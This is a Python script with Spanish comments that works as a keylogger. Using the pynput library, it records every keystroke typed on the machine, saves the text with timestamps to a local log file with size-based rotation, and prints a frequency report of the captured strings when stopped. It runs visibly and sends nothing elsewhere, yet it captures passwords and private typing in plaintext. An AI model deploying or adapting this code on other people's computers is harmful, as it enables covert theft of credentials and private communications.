from pynput.keyboard import Listener, Key
from datetime import datetime
import os
from collections import Counter

LOG_FILE = "keylog.txt"
MAX_LOG_SIZE = 5 * 1024 * 1024  # 5 MB, rotación simple
buffer = ""  # para acumular texto antes de guardarlo

def rotate_log_if_needed():
    try:
        if os.path.exists(LOG_FILE) and os.path.getsize(LOG_FILE) >= MAX_LOG_SIZE:
            timestamp = datetime.now().strftime("%Y%m%d%H%M%S")
            new_name = f"{LOG_FILE}.{timestamp}.bak"
            os.rename(LOG_FILE, new_name)
            open(LOG_FILE, "w", encoding="utf-8").close()
    except Exception as e:
        print("Error al rotar log:", e)

def save_buffer():
    global buffer
    if buffer.strip():  # solo guardar si hay texto
        rotate_log_if_needed()
        time_stamp = datetime.now().strftime('%Y-%m-%d %H:%M:%S')
        line = f"[{time_stamp}] {buffer.strip()}\n"
        try:
            with open(LOG_FILE, "a", encoding="utf-8") as f:
                f.write(line)
        except Exception as e:
            print("No se pudo escribir en el log:", e)
    buffer = ""  # reiniciar buffer

def on_press(key):
    global buffer
    try:
        if key == Key.space:
            buffer += " "
        elif key == Key.enter:
            save_buffer()
        elif key == Key.backspace:
            buffer = buffer[:-1]  # eliminar último carácter
        elif isinstance(key, Key):
            # ignorar otras teclas especiales (shift, ctrl, etc.)
            pass
        else:
            buffer += key.char
    except AttributeError:
        pass  # ignorar teclas sin char

def generate_report(log_path=LOG_FILE, top_n=30):
    if not os.path.exists(log_path):
        print("No existe el fichero de log.")
        return

    counts = Counter()
    try:
        with open(log_path, "r", encoding="utf-8") as f:
            for line in f:
                parts = line.strip().split("] ", 1)
                if len(parts) == 2:
                    key_repr = parts[1]
                    counts[key_repr] += 1
    except Exception as e:
        print("Error leyendo log:", e)
        return

    print(f"\nInforme de cadenas (top {top_n}):")
    for key, c in counts.most_common(top_n):
        print(f"{key:30} : {c}")
    print(f"\nTotal cadenas: {sum(counts.values())}")

if __name__ == "__main__":
    print("Iniciando listener. Presiona Ctrl+C para detener.")
    try:
        with Listener(on_press=on_press) as listener:
            listener.join()
    except KeyboardInterrupt:
        print("\nListener detenido por usuario.")
        print("Generando reporte local...")
        save_buffer()  # guardar lo que haya pendiente
        generate_report()